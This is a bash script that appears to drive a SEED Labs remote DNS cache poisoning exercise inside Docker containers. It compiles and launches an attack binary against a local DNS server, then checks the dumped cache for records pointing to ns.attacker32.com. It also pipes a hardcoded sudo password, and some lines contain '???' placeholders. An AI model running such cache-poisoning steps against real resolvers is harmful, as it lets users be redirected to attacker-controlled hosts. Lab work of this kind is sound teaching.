#!/bin/bash
D="sudo -S"
c() { printf 'dees\n' | $D docker exec "$@" 2>&1; }
cd /home/seed/lab13/remote/volumes || exit 1
python3 gen_dns_request.py > /dev/null 2>&1
python3 gen_dns_response.py > /tmp/g.log 2>&1
grep ??? /tmp/g.log
gcc -O2 -o attack attack.c || exit 1
echo "build ok"
IFACE=$(ip -br addr | awk '/10\.9\.0\.1\//{print $1; exit}')
c local-dns-server-10.9.0.53 rndc flush
c user-10.9.0.5 dig example.com NS +short > /dev/null
printf 'dees\n' | $D docker exec -d -w /volumes seed-attacker timeout 30 ./attack $IFACE
sleep 4
c seed-attacker pgrep -af attack
sleep 20
c local-dns-server-10.9.0.53 rndc dumpdb -cache
echo "--- attacker hits"
c local-dns-server-10.9.0.53 grep -c attacker /var/cache/bind/dump.db
c local-dns-server-10.9.0.53 grep -n "example.com.*NS" /var/cache/bind/dump.db | head -3
echo "--- ??"
c user-10.9.0.5 dig www.example.com +short
c user-10.9.0.5 dig @ns.attacker32.com www.example.com +short
c seed-attacker pkill -f attack 2>/dev/null
echo "=== DONE"